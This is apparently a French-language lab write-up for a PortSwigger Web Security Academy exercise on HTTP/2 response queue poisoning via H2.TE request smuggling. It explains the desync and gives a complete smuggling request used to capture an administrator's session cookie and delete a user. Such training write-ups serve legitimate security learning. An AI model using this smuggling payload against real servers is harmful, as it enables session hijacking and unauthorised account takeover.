---
icon: right-left
---

# Empoisonnement queue poisoning avec H2.TE

### Response queue poisoning via H2.TE request smuggling

{% embed url="https://portswigger.net/web-security/request-smuggling/advanced/response-queue-poisoning/lab-request-smuggling-h2-response-queue-poisoning-via-te-request-smuggling" %}

* Profiter d’une vulnérabilité de _request smuggling_ pour empoisonner la file de réponses.
* Utiliser cet empoisonnement pour accéder au panneau d’administration `/admin`.
* Récupérer la requête de l’administrateur (et donc sa cookie de session) au moment où il se connecte, puis supprimer l’utilisateur `carlos`.

#### Contexte technique

* L’application accepte des requêtes **HTTP/2** côté front-end.
* Le front-end **downgrade** ces requêtes HTTP/2 vers HTTP/1, même lorsque la longueur est ambiguë.
* L’attaque repose sur une désynchronisation de type **H2.TE** :
  * On envoie une requête HTTP/2 contenant à la fois :
    * un en-tête `Transfer-Encoding: chunked`
    * un en-tête `Content-Length`
* La connexion vers le back-end est **réinitialisée toutes les 10 requêtes** :
  * si la connexion est « cassée », il suffit d’envoyer quelques requêtes normales pour repartir sur une connexion propre.
* En HTTP/2, on n’a pas besoin de définir `Content-Length` normalement, ce qui rend la présence simultanée de `Transfer-Encoding` et `Content-Length` ambiguë et exploitable.

#### Requête d’attaque

```http
POST / HTTP/2
Host: 0afc007a0423d9b980403f2c00dd00d7.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 120

0

GET / HTTP/1.1
Host: 0afc007a0423d9b980403f2c00dd00d7.web-security-academy.net
Content-Length: 12

testing=test
```

* La partie HTTP/2 est vue par le front-end, qui la convertit en HTTP/1 pour le back-end.
* À cause de l’ambiguïté `H2.TE`, le back-end interprète différemment la fin de la requête.
* La ligne `GET / HTTP/1.1` et ce qui suit sont **furtivement injectés** comme début de la prochaine requête dans la file côté back-end.

Nous **récupérons la requête de l’admin empoisonnée**, ce qui nous permet d’obtenir : sa **cookie de session**.

<figure><img src="../../.gitbook/assets/{606041C0-7B5F-4BC8-A64C-6FCDB7449828}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{856ABF65-A462-44BA-827E-E044AB503A36}.png" alt=""><figcaption></figcaption></figure>
